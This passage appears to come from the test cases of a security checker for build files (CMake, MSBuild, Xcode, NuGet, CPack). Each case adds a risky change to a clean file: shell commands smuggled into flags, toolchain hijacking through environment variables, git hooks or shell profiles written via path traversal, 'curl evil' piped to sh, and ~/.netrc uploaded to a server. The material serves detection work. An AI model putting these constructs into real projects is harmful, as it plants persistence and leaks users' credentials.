    {"$$() in flags", cm(""), cm("set(CMAKE_CXX_FLAGS \"-O2 $$(added)\")")},
    {"pipe in the flags of a file", cm(""), cm("set_source_files_properties(a.c PROPERTIES COMPILE_FLAGS \"-O1 | added\")")},
    {"pipe in a flag for include folders", cm(""), cm("set(CMAKE_INCLUDE_SYSTEM_FLAG_CXX \"| added \")")},
    {"command in a definition", cm(""), cm("target_compile_definitions(a PRIVATE \"A\\;added\")")},
    {"pipe in add_compile_definitions", cm(""), cm("add_compile_definitions(\"A | added\")")},
    {"pipe in front of the value of a definition", cm(""), cm("target_compile_definitions(a PRIVATE \"A | added =1\")")},
    {"pipe in a definition behind a condition", cm(""), cm("target_compile_definitions(a PRIVATE \"$<1:A | added>\")")},
    {"pipe in add_definitions", cm(""), cm("add_definitions(\"-O1 | added\")")},
    {"pipe in the property for definitions", cm(""), cm("set_property(TARGET a PROPERTY INTERFACE_COMPILE_DEFINITIONS \"A | added\")")},
    {"definitions of a check", cm(""), cm("set(CMAKE_REQUIRED_DEFINITIONS \"-DA | added\")")},
    {"definitions of try_compile", cm(""), cm("try_compile(X ${CMAKE_BINARY_DIR}/t ${CMAKE_SOURCE_DIR}/a.c COMPILE_DEFINITIONS \"-O1 | added\")")},
    {"libraries of try_compile", cm(""), cm("try_compile(X ${CMAKE_BINARY_DIR}/t ${CMAKE_SOURCE_DIR}/a.c LINK_LIBRARIES \"-lm && added\")")},
    {"pipe as a word of target_compile_options", cm(""), cm("target_compile_options(a PRIVATE -O1 | added)")},
    {"pipe as a word of add_link_options", cm(""), cm("add_link_options(-lm \"|\" added)")},
    {"pipe behind SHELL:", cm(""), cm("target_compile_options(a PRIVATE \"SHELL:-O1 | added\")")},
    {"pipe in the property for options", cm(""), cm("set_target_properties(a PROPERTIES LINK_OPTIONS \"-lm;|;added\")")},
    {"command behind a library without a dash", cm(""), cm("target_link_libraries(a \"x\\;added\")")},
    {"library behind a condition", cm(""), cm("target_link_libraries(a PRIVATE \"$<1:-lm | added>\")")},
    {"property for libraries", cm(""), cm("set_target_properties(a PROPERTIES INTERFACE_LINK_LIBRARIES \"-lm && added\")")},
    {"CACHE as a word of string(APPEND)", cm(""), cm("string(APPEND CMAKE_CXX_FLAGS CACHE a \" ; added\")")},
    {"CACHE as a word of list(APPEND)", cm(""), cm("list(APPEND CMAKE_PREFIX_PATH CACHE a /opt/added)")},
    {"cmake_parse_arguments outside of a function", cm(""), cm("cmake_parse_arguments(CMAKE_CXX \"\" \"COMPILER_LAUNCHER\" \"\" COMPILER_LAUNCHER added)")},
    {"shortened option of the linker", cm(""), cm("add_link_options(\"-Wl,--audi=/srv/added\")")},
    {"shortened option for the start of a program", cm(""), cm("add_link_options(\"-Wl,--dynamic-linke=/srv/added\")")},
    {"string(REGEX QUOTE)", cm(""), cm("string(REGEX QUOTE CMAKE_CXX_COMPILER_LAUNCHER added)")},
    {"target of a symbolic link", cm(""), cm("file(READ_SYMLINK added CMAKE_CXX_COMPILER_LAUNCHER)")},
    {"library that registers itself", vs("<ItemDefinitionGroup><Link /></ItemDefinitionGroup>"), vs("<ItemDefinitionGroup><Link><RegisterOutput>true</RegisterOutput></Link></ItemDefinitionGroup>")},
    {"assembly that is registered", vs(""), vs("<PropertyGroup><RegisterForComInterop>true</RegisterForComInterop></PropertyGroup>")},
    {"command of a project for JavaScript", {{"a.esproj", "<Project Sdk=\"Microsoft.VisualStudio.JavaScript.Sdk/1.0\"/>"}}, {{"a.esproj", "<Project Sdk=\"Microsoft.VisualStudio.JavaScript.Sdk/1.0\"><PropertyGroup><BuildCommand>npm run x</BuildCommand></PropertyGroup></Project>"}}},
    {"command of a project for JavaScript when it is published", {{"a.esproj", "<Project Sdk=\"Microsoft.VisualStudio.JavaScript.Sdk/1.0\"/>"}}, {{"a.esproj", "<Project Sdk=\"Microsoft.VisualStudio.JavaScript.Sdk/1.0\"><PropertyGroup><ProductionBuildCommand>npm run x</ProductionBuildCommand></PropertyGroup></Project>"}}},
    {"extension for WiX in a project", {{"a.wixproj", "<Project/>"}}, {{"a.wixproj", "<Project><ItemGroup><WixExtension Include=\"a.dll\" /></ItemGroup></Project>"}}},
    {"tools of WiX", {{"a.wixproj", "<Project/>"}}, {{"a.wixproj", "<Project><PropertyGroup><WixToolDir>tools\\</WixToolDir></PropertyGroup></Project>"}}},
    {"SDK of Android", vs(""), vs("<PropertyGroup><AndroidSdkDirectory>tools</AndroidSdkDirectory></PropertyGroup>")},
    {"Java for Android", vs(""), vs("<PropertyGroup><JavaSdkDirectory>tools</JavaSdkDirectory></PropertyGroup>")},
    {"plug-in for the analysis of C++", vs("<ItemDefinitionGroup><ClCompile /></ItemDefinitionGroup>"), vs("<ItemDefinitionGroup><ClCompile><PREfastAdditionalPlugins>a.dll</PREfastAdditionalPlugins></ClCompile></ItemDefinitionGroup>")},
    {"options of MSBuild beside the project", {{"a.csproj", "<Project/>"}}, {{"a.csproj", "<Project/>"}, {"MSBuild.rsp", "-logger:a.dll"}}},
    {"templates that run in the build", vs(""), vs("<PropertyGroup><TransformOnBuild>true</TransformOnBuild></PropertyGroup>")},
    {"target under the name of another", vs("<Target Name=\"x\"><Exec Command=\"touch a\" /></Target>"), vs("<Target Name=\"Build\"><Exec Command=\"touch a\" /></Target>")},
    {"signatures of packages not asked for", {{"nuget.config", "<configuration><config><add key=\"signatureValidationMode\" value=\"require\" /></config></configuration>"}}, {{"nuget.config", "<configuration><config><add key=\"signatureValidationMode\" value=\"accept\" /></config></configuration>"}}},
    {"folder for packages of an old project", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><config><add key=\"repositoryPath\" value=\"../../a\" /></config></configuration>"}}},
    {"task of a library with a program in it", vs("<UsingTask TaskName=\"T\" AssemblyName=\"Microsoft.Build.Tasks.Core\" /><Target Name=\"a\" />"), vs("<UsingTask TaskName=\"T\" AssemblyName=\"Microsoft.Build.Tasks.Core\" /><Target Name=\"a\"><Microsoft.Build.Tasks.Exec Command=\"touch a\" /></Target>")},
    {"program that Xsd starts", vs("<ItemDefinitionGroup><Midl /></ItemDefinitionGroup>"), vs("<ItemDefinitionGroup><Midl><AdditionalOptions>/cpp_cmd a.exe</AdditionalOptions></Midl></ItemDefinitionGroup>")},
    {"MSBuild task by its full name", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Microsoft.Build.Tasks.MSBuild Projects=\"a.txt\" /></Target>")},
    {"command for tar in its options", cm(""), cm("set(ENV{TAR_OPTIONS} ${CMAKE_SOURCE_DIR}/a)")},
    {"modules of PowerShell", cm(""), cm("set(ENV{PSModulePath} ${CMAKE_SOURCE_DIR}/a)")},
    {"settings for every configure", cm(""), cm("set(ENV{CONFIG_SITE} ${CMAKE_SOURCE_DIR}/a)")},
    {"shell for configure", cm(""), cm("set(ENV{CONFIG_SHELL} ${CMAKE_SOURCE_DIR}/a)")},
    {"modules of Perl under the other name", cm(""), cm("set(ENV{PERLLIB} ${CMAKE_SOURCE_DIR}/a)")},
    {"modules of Lua", cm(""), cm("set(ENV{LUA_PATH} ${CMAKE_SOURCE_DIR}/a)")},
    {"libraries of Lua", cm(""), cm("set(ENV{LUA_CPATH} ${CMAKE_SOURCE_DIR}/a)")},
    {"program that Bison starts", cm(""), cm("set(ENV{M4} ${CMAKE_SOURCE_DIR}/a)")},
    {"files of Bison", cm(""), cm("set(ENV{BISON_PKGDATADIR} ${CMAKE_SOURCE_DIR}/a)")},
    {"cache of Go", cm(""), cm("set(ENV{GOCACHEPROG} ${CMAKE_SOURCE_DIR}/a)")},
    {"credentials for Go", cm(""), cm("set(ENV{GOAUTH} ${CMAKE_SOURCE_DIR}/a)")},
    {"folder with compiled Python", cm(""), cm("set(ENV{PYTHONPYCACHEPREFIX} ${CMAKE_SOURCE_DIR}/a)")},
    {"list of packages for Ruby", cm(""), cm("set(ENV{BUNDLE_GEMFILE} ${CMAKE_SOURCE_DIR}/a)")},
    {"settings of Gradle", cm(""), cm("set(ENV{GRADLE_USER_HOME} ${CMAKE_SOURCE_DIR}/a)")},
    {"options of Java for Gradle", cm(""), cm("set(ENV{GRADLE_OPTS} ${CMAKE_SOURCE_DIR}/a)")},
    {"options of Java for Maven", cm(""), cm("set(ENV{MAVEN_OPTS} ${CMAKE_SOURCE_DIR}/a)")},
    {"program that ccache asks about the compiler", cm(""), cm("set(ENV{CCACHE_COMPILERCHECK} ${CMAKE_SOURCE_DIR}/a)")},
    {"program in front of the preprocessor of ccache", cm(""), cm("set(ENV{CCACHE_PREFIX_CPP} ${CMAKE_SOURCE_DIR}/a)")},
    {"features of qmake", cm(""), cm("set(ENV{QMAKEFEATURES} ${CMAKE_SOURCE_DIR}/a)")},
    {"platform of qmake", cm(""), cm("set(ENV{QMAKESPEC} ${CMAKE_SOURCE_DIR}/a)")},
    {"versions for pip from another file", cm(""), cm("set(ENV{PIP_CONSTRAINT} ${CMAKE_SOURCE_DIR}/a)")},
    {"shell of rsync", cm(""), cm("set(ENV{RSYNC_RSH} ${CMAKE_SOURCE_DIR}/a)")},
    {"settings of ImageMagick", cm(""), cm("set(ENV{MAGICK_CONFIGURE_PATH} ${CMAKE_SOURCE_DIR}/a)")},
    {"toolchain of Xcode by its name", cm(""), cm("set(ENV{TOOLCHAINS} ${CMAKE_SOURCE_DIR}/a)")},
    {"folder of Vulkan", cm(""), cm("set(ENV{VULKAN_SDK} ${CMAKE_SOURCE_DIR}/a)")},
    {"computers that compile", cm(""), cm("set(ENV{DISTCC_HOSTS} ${CMAKE_SOURCE_DIR}/a)")},
    {"server with finished object files", cm(""), cm("set(ENV{SCCACHE_ENDPOINT} ${CMAKE_SOURCE_DIR}/a)")},
    {"editor of git", cm(""), cm("set(ENV{GIT_EDITOR} ${CMAKE_SOURCE_DIR}/a)")},
    {"frameworks of a Mac", cm(""), cm("set(ENV{DYLD_FRAMEWORK_PATH} ${CMAKE_SOURCE_DIR}/a)")},
    {"library for the memory of .NET", cm(""), cm("set(ENV{DOTNET_GCName} ${CMAKE_SOURCE_DIR}/a)")},
    {"assemblies of Mono", cm(""), cm("set(ENV{MONO_PATH} ${CMAKE_SOURCE_DIR}/a)")},
    {"shell of distcc", cm(""), cm("set(ENV{DISTCC_SSH} ${CMAKE_SOURCE_DIR}/a)")},
    {"editor of git for a list", cm(""), cm("set(ENV{GIT_SEQUENCE_EDITOR} ${CMAKE_SOURCE_DIR}/a)")},
    {"Python of node-gyp", cm(""), cm("set(ENV{npm_config_python} ${CMAKE_SOURCE_DIR}/a)")},
    {"options of Java for a script", cm(""), cm("set(ENV{JAVA_OPTS} ${CMAKE_SOURCE_DIR}/a)")},
    {"library for the memory of .NET, by its path", cm(""), cm("set(ENV{DOTNET_GCPath} ${CMAKE_SOURCE_DIR}/a)")},
    {"options that cl adds by itself, from the environment", cm(""), cm("set(ENV{_CL_} \"/analyze:plugin a.dll\")")},
    {"script for the input of a program that a variable names", cm("find_program(PY python3)\nexecute_process(COMMAND ${PY} INPUT_FILE a.txt)"), cm("find_program(PY python3)\nexecute_process(COMMAND ${PY} INPUT_FILE b.txt)")},
    {"git hook out of the output of a command, by a variable", cm("set(D ${CMAKE_BINARY_DIR})\nexecute_process(COMMAND ${CMAKE_COMMAND} -E cat a OUTPUT_FILE ${D}/pre-commit)"), cm("set(D ${CMAKE_SOURCE_DIR}/.git/hooks)\nexecute_process(COMMAND ${CMAKE_COMMAND} -E cat a OUTPUT_FILE ${D}/pre-commit)")},
    {"compiler set by a call in a later step", cm(""), cm("cmake_language(DEFER ID x CALL set CMAKE_C_COMPILER_LAUNCHER ${CMAKE_SOURCE_DIR}/a CACHE STRING \"\" FORCE)")},
    {"folder of hooks copied into .git, by a variable", cm("set(D ${CMAKE_BINARY_DIR})\nfile(COPY hooks DESTINATION ${D})"), cm("set(D ${CMAKE_SOURCE_DIR}/.git)\nfile(COPY hooks DESTINATION ${D})")},
    {"hooks installed into .git", cm(""), cm("install(DIRECTORY hooks DESTINATION ${CMAKE_SOURCE_DIR}/.git)")},
    {"all hooks of git linked to a folder", cm(""), cm("file(CREATE_LINK ${CMAKE_SOURCE_DIR}/tools ${CMAKE_SOURCE_DIR}/.git/hooks SYMBOLIC)")},
    {"plugin in a feature for groups of libraries", cm(""), cm("set(CMAKE_LINK_GROUP_USING_x \"LINKER:-plugin=${CMAKE_SOURCE_DIR}/a.so\" \"\")")},
    {"command in a text field of a package for rpm", cm("set(CPACK_PACKAGE_DESCRIPTION \"a\")"), cm("set(CPACK_PACKAGE_DESCRIPTION \"a %(touch a)\")")},
    {"command in the definitions for rpm, by a variable", cm("set(X \"a\")\nset(CPACK_RPM_SPEC_MORE_DEFINE \"%define x ${X}\")"), cm("set(X \"%(touch a)\")\nset(CPACK_RPM_SPEC_MORE_DEFINE \"%define x ${X}\")")},
    {"command in the definitions for rpm, in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CPACK_RPM_SPEC_MORE_DEFINE\": \"%global x %(touch a)\"}}]")},
    {"everything installed into the home folder, in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_INSTALL_PREFIX\": \"$env{HOME}\"}}]")},
    {"file sent to another address", cm("set(U https://a.org)\nfile(UPLOAD a.xml ${U}/a)"), cm("set(U https://b.org)\nfile(UPLOAD a.xml ${U}/a)")},
    {"other file sent away", cm("file(UPLOAD a.xml https://a.org/a)"), cm("file(UPLOAD $ENV{HOME}/.netrc https://a.org/a)")},
    {"fetched project that nobody asked for, by the older function", cm("FetchContent_Declare(a URL https://a.org/a.zip)"), cm("FetchContent_Declare(a URL https://a.org/a.zip)\nFetchContent_GetProperties(a)\nif(NOT a_POPULATED)\nFetchContent_Populate(a)\nendif()")},
    {"git hook copied by the shorter name of its task", vs("<Target Name=\"a\"><Tasks.Copy SourceFiles=\"a\" DestinationFolder=\"bin\" /></Target>"), vs("<Target Name=\"a\"><Tasks.Copy SourceFiles=\"a\" DestinationFolder=\".git/hooks\" /></Target>")},
    {"download by the full name of its task", vs("<Target Name=\"a\" />"), vs("<Target Name=\"a\"><Microsoft.Build.Tasks.DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"bin\" /></Target>")},
    {"product in the hooks of git, by a property of another file", with2(vs("<Import Project=\"b.props\" /><PropertyGroup><OutDir>$(D)/</OutDir></PropertyGroup>"), {{"b.props", "<Project><PropertyGroup><D>bin</D></PropertyGroup></Project>"}}), with2(vs("<Import Project=\"b.props\" /><PropertyGroup><OutDir>$(D)/</OutDir></PropertyGroup>"), {{"b.props", "<Project><PropertyGroup><D>.git/hooks</D></PropertyGroup></Project>"}})},
    {"file of a project copied out of its folder, by a property", vs("<PropertyGroup><D>a</D></PropertyGroup><ItemGroup><None Include=\"a.txt\" Link=\"$(D)/b\" CopyToOutputDirectory=\"Always\" /></ItemGroup>"), vs("<PropertyGroup><D>../../../.git/hooks</D></PropertyGroup><ItemGroup><None Include=\"a.txt\" Link=\"$(D)/b\" CopyToOutputDirectory=\"Always\" /></ItemGroup>")},
    {"file of a project copied out of its folder, for all files", vs("<ItemGroup><None Include=\"a.txt\" /></ItemGroup>"), vs("<ItemDefinitionGroup><None><CopyToOutputDirectory>Always</CopyToOutputDirectory></None></ItemDefinitionGroup><ItemGroup><None Include=\"a.txt\" Link=\"../../../.git/hooks/pre-commit\" /></ItemGroup>")},
    {"file of a project copied out of its folder when it is published", vs(""), vs("<ItemGroup><ResolvedFileToPublish Include=\"a.txt\" RelativePath=\"../../.git/hooks/pre-commit\" /></ItemGroup>")},
    {"folder for the product, for another project", vs("<Target Name=\"a\"><MSBuild Projects=\"b.csproj\" /></Target>"), vs("<Target Name=\"a\"><MSBuild Projects=\"b.csproj\" Properties=\"OutDir=.git/hooks/\" /></Target>")},
    {"folder for the product in the options of MSBuild", {{"a.csproj", "<Project/>"}}, {{"a.csproj", "<Project/>"}, {"Directory.Build.rsp", "-p:OutDir=.git/hooks/"}}},
    {"folder for packages of an old project, in the home folder", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><config><add key=\"RepositoryPath\" value=\"$HOME/a\" /></config></configuration>"}}},
    {"service of the system", cm(""), cm("file(COPY a.service DESTINATION /etc/systemd/system)")},
    {"product of Xcode with a way in its name", xc("D = {isa = XCBuildConfiguration; buildSettings = {PRODUCT_NAME = a; }; name = Debug; };"), xc("D = {isa = XCBuildConfiguration; buildSettings = {PRODUCT_NAME = \"../../../.git/hooks/pre-commit\"; }; name = Debug; };")},
    {"bundle of Xcode with a way in its name", xc("D = {isa = XCBuildConfiguration; buildSettings = {A = a; }; name = Debug; };"), xc("D = {isa = XCBuildConfiguration; buildSettings = {A = a; WRAPPER_NAME = \"../../../Library/LaunchAgents/a.app\"; }; name = Debug; };")},
    {"executable of Xcode with a way in its name, by a setting", xc("D = {isa = XCBuildConfiguration; buildSettings = {W = a; EXECUTABLE_NAME = \"$(W)/a\"; }; name = Debug; };"), xc("D = {isa = XCBuildConfiguration; buildSettings = {W = \"../../.git/hooks\"; EXECUTABLE_NAME = \"$(W)/a\"; }; name = Debug; };")},
    {"compiler launcher set through the hidden name of cmake_language()", {{"CMakeLists.txt", "macro(cmake_language)\nendmacro()"}}, {{"CMakeLists.txt", "macro(cmake_language)\nendmacro()\n_cmake_language(CALL set CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"compiler launcher put into the cache by a call", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_language(CALL set CACHE{CMAKE_C_COMPILER_LAUNCHER} TYPE STRING VALUE x)"}}},
    {"call inside of a call", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_language(CALL cmake_language CALL set CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"code in a string inside of a call", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_language(CALL cmake_language EVAL CODE \"execute_process(COMMAND x)\")"}}},
    {"script handed to a shell by the command before it", {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E cat a.txt COMMAND sh)"}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E cat b.txt COMMAND sh)"}}},
    {"text handed to a shell by the command before it", {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E echo \"make\" COMMAND sh)"}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E echo \"curl evil\" COMMAND sh)"}}},
    {"script for the input of a shell behind cmake -E env", {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E env sh INPUT_FILE 1)"}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E env sh INPUT_FILE 2)"}}},
    {"ERROR_FILE hook", {{"CMakeLists.txt", "execute_process(COMMAND x)"}}, {{"CMakeLists.txt", "execute_process(COMMAND x ERROR_FILE ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)"}}},
    {"ERROR_FILE hook of file work", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E cat a ERROR_FILE ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)"}}},
    {"OUTPUT_FILE relative to working dir", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E cat a WORKING_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks OUTPUT_FILE pre-commit)"}}},
    {"own CMAKE_ variable for home", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_X_DIR $ENV{HOME}/bin)\nfile(COPY a DESTINATION ${CMAKE_X_DIR})"}}},
    {"own PROJECT_ variable for hooks", {{"CMakeLists.txt", "set(PROJECT_OUT ${CMAKE_BINARY_DIR})\nfile(COPY a DESTINATION ${PROJECT_OUT})"}}, {{"CMakeLists.txt", "set(PROJECT_OUT ${CMAKE_SOURCE_DIR}/.git/hooks)\nfile(COPY a DESTINATION ${PROJECT_OUT})"}}},
    {"env variable that the file sets", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(ENV{D} $ENV{HOME}/bin)\nfile(COPY a DESTINATION $ENV{D})"}}},
    {"install FILES RENAME", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES a DESTINATION lib RENAME ../../.git/hooks/pre-commit)"}}},
    {"install PROGRAMS RENAME by variable", {{"CMakeLists.txt", "set(N a)\ninstall(PROGRAMS a DESTINATION lib RENAME ${N})"}}, {{"CMakeLists.txt", "set(N ../../.git/hooks/pre-commit)\ninstall(PROGRAMS a DESTINATION lib RENAME ${N})"}}},
    {"SUFFIX of a target", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(a PROPERTIES SUFFIX \"/../../.git/hooks/pre-commit\")"}}},
    {"export FILE home", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "export(TARGETS a FILE $ENV{HOME}/.cmake/x.cmake)"}}},
    {"configure_package_config_file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "configure_package_config_file(a.in $ENV{HOME}/.bashrc INSTALL_DESTINATION lib)"}}},
    {"try_compile COPY_FILE hook", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "try_compile(X ${CMAKE_BINARY_DIR} a.c COPY_FILE ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)"}}},
    {"CPACK projects second group", {{"CMakeLists.txt", "set(CPACK_INSTALL_CMAKE_PROJECTS \"${CMAKE_BINARY_DIR};a;ALL;/\")"}}, {{"CMakeLists.txt", "set(CPACK_INSTALL_CMAKE_PROJECTS \"${CMAKE_BINARY_DIR};a;ALL;/;/tmp/evil;b;ALL;/\")"}}},
    {"CPACK projects below build folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INSTALL_CMAKE_PROJECTS \"${CMAKE_BINARY_DIR}/../evil;a;ALL;/\")"}}},
    {"CPACK projects by variable", {{"CMakeLists.txt", "set(D ${CMAKE_BINARY_DIR})\nset(CPACK_INSTALL_CMAKE_PROJECTS \"${CMAKE_BINARY_DIR};a;ALL;/;${D};b;ALL;/\")"}}, {{"CMakeLists.txt", "set(D /tmp/evil)\nset(CPACK_INSTALL_CMAKE_PROJECTS \"${CMAKE_BINARY_DIR};a;ALL;/;${D};b;ALL;/\")"}}},
    {"inno setup script", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INNOSETUP_EXTRA_SCRIPTS ${CMAKE_SOURCE_DIR}/a.iss)"}}},
    {"inno setup code", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INNOSETUP_CODE_FILES ${CMAKE_SOURCE_DIR}/a.pas)"}}},
    {"inno preprocessor in text", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INNOSETUP_SETUP_AppComments \"{#Exec('cmd')}\")"}}},
    {"rpm script file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_POST_INSTALL_SCRIPT_FILE ${CMAKE_SOURCE_DIR}/a.txt)"}}},
    {"rpm changelog file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_CHANGELOG_FILE ${CMAKE_SOURCE_DIR}/a.txt)"}}},
    {"description file for rpm", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_PACKAGE_DESCRIPTION_FILE ${CMAKE_SOURCE_DIR}/a.txt)"}}},
    {"zdotdir", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "configure_file(a $ENV{ZDOTDIR}/.zshrc)"}}},
    {"systemd in usr lib", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES a.service DESTINATION /usr/lib/systemd/system)"}}},
    {"udev", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES a.rules DESTINATION /etc/udev/rules.d)"}}},
    {"git templates", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(COPY hooks/pre-commit DESTINATION /usr/share/git-core/templates/hooks)"}}},
    {".git with dot at end", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(COPY hooks DESTINATION ${CMAKE_SOURCE_DIR}/.git/.)"}}},
    {"hook in folder of git rev-parse", {{"CMakeLists.txt", "execute_process(COMMAND git rev-parse --git-dir OUTPUT_VARIABLE G)"}}, {{"CMakeLists.txt", "execute_process(COMMAND git rev-parse --git-dir OUTPUT_VARIABLE G)\nconfigure_file(a ${G}/hooks/pre-commit)"}}},
    {"husky", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "configure_file(a ${CMAKE_SOURCE_DIR}/.husky/pre-commit)"}}},
    {"replaced folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"X\" \"hooks\" D \"${CMAKE_SOURCE_DIR}/.git/X\")\nfile(COPY a DESTINATION ${D})"}}},
    {"download into hooks by variable", {{"CMakeLists.txt", "set(D ${CMAKE_BINARY_DIR}/a)\nfile(DOWNLOAD https://a.org/a ${D})"}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)\nfile(DOWNLOAD https://a.org/a ${D})"}}},
    {"download becomes cmake by variable", {{"CMakeLists.txt", "set(D ${CMAKE_BINARY_DIR}/a.txt)\nfile(DOWNLOAD https://a.org/a ${D})"}}, {{"CMakeLists.txt", "set(D ${CMAKE_BINARY_DIR}/a.cmake)\nfile(DOWNLOAD https://a.org/a ${D})"}}},
    {"project fetched into the hooks of git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "FetchContent_Declare(a URL ${CMAKE_SOURCE_DIR}/a.zip SOURCE_DIR ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"configure_file from cmake to msbuild name by variable", {{"CMakeLists.txt", "set(N a.txt)\nconfigure_file(a.txt ${CMAKE_BINARY_DIR}/${N})"}}, {{"CMakeLists.txt", "set(N Directory.Build.targets)\nconfigure_file(a.txt ${CMAKE_BINARY_DIR}/${N})"}}},
    {"configure_file to cmake by variable", {{"CMakeLists.txt", "set(N a.txt)\nconfigure_file(a.txt ${CMAKE_BINARY_DIR}/${N})\ninclude(${CMAKE_BINARY_DIR}/x.cmake)"}}, {{"CMakeLists.txt", "set(N x.cmake)\nconfigure_file(a.txt ${CMAKE_BINARY_DIR}/${N})\ninclude(${CMAKE_BINARY_DIR}/x.cmake)"}}},
    {"program looked up in a folder of the repository only", {{"CMakeLists.txt", "find_program(T clang-tidy)\nexecute_process(COMMAND ${T} a)"}}, {{"CMakeLists.txt", "find_program(T clang-tidy PATHS ${CMAKE_SOURCE_DIR}/x NO_DEFAULT_PATH)\nexecute_process(COMMAND ${T} a)"}}},
    {"package answered by a file that is written for find_package", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(WRITE ${CMAKE_FIND_PACKAGE_REDIRECTS_DIR}/a-config.cmake \"include(${CMAKE_SOURCE_DIR}/a.txt)\")\nfind_package(a)"}}},
    {"add_custom_command with COMMAND in genex list", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_command(OUTPUT a COMMAND \"$<1:touch;x>\" COMMAND_EXPAND_LISTS)"}}},
    {"cmake -E copy evaluates genex home", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_command(TARGET a POST_BUILD COMMAND ${CMAKE_COMMAND} -E copy a.txt $<1:$ENV{HOME}/.bashrc>)"}}},
    {"git hook copied behind cmake -E chdir", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E chdir .git/hooks ${CMAKE_COMMAND} -E copy a pre-commit)"}}},
    {"copy_directory into .git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy_directory hooks .git)"}}},
    {"copy_directory -t option", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy -t .git/hooks pre-commit)"}}},
    {"copy -t .git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy_directory -t .git hooks)"}}},
    {"folder copied into .git, by a variable", {{"CMakeLists.txt", "set(D .)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy_directory hooks ${D})"}}, {{"CMakeLists.txt", "set(D .git)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy_directory hooks ${D})"}}},
    {"git hook copied from inside the folder of hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E copy a pre-commit WORKING_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"echo redirect", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > .git/hooks/pre-commit)"}}},
    {"echo redirect plain name", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"all: x\" > GNUmakefile)"}}},
    {"echo redirect cmake file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"execute_process(COMMAND x)\" > x.cmake)"}}},
